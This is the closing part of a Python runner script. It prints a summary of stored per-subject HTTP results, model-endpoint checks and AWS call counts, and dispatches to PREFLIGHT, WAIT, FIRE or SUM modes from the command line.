        fin.get("intent"), fin.get("stage"), fin.get("ok"), fin.get("fire"), fin.get("deadline_hit")))
    print("### SUM op_ok=%s mantle_ok=%s mantle_models=%s im200=%s mint=%s aws=%s" % (
        vh.get("op_ok_n"), vh.get("mantle_ok_n"), vh.get("mantle_models_ok_n"),
        vh.get("im_200_n"), vh.get("mint_ok_n"), fin.get("aws_calls")))
    for sub, x in sorted((fin.get("per") or {}).items()):
        im = x.get("im") or {}
        s2 = x.get("s2") or {}
        s3 = x.get("s3") or {}
        mt = ((x.get("mantle") or {}).get("opus") or {})
        mf = ((x.get("mantle") or {}).get("fable52") or {})
        print("  %s sts=%s im=%s/%s s2=%s/%s s3=%s/%s mt_opus=%s/%s mt_fable=%s/%s" % (
            sub, x.get("sts"), im.get("http"), (im.get("code") or "")[:18],
            s2.get("http"), s2.get("chars"), s3.get("http"), s3.get("chars"),
            mt.get("http"), mt.get("chars"), mf.get("http"), mf.get("chars")))
    return 0 if fin.get("ok") else 1


def main():
    mode = (sys.argv[1] if len(sys.argv) > 1 else "").upper()
    if mode == "PREFLIGHT":
        return preflight()
    if mode == "WAIT":
        return wait_once()
    if mode == "FIRE":
        return fire()
    if mode == "SUM":
        return sum_main()
    print("usage: runner_quargap2_746827.py PREFLIGHT|WAIT|FIRE|SUM")
    return 2


if __name__ == "__main__":
    sys.exit(main())
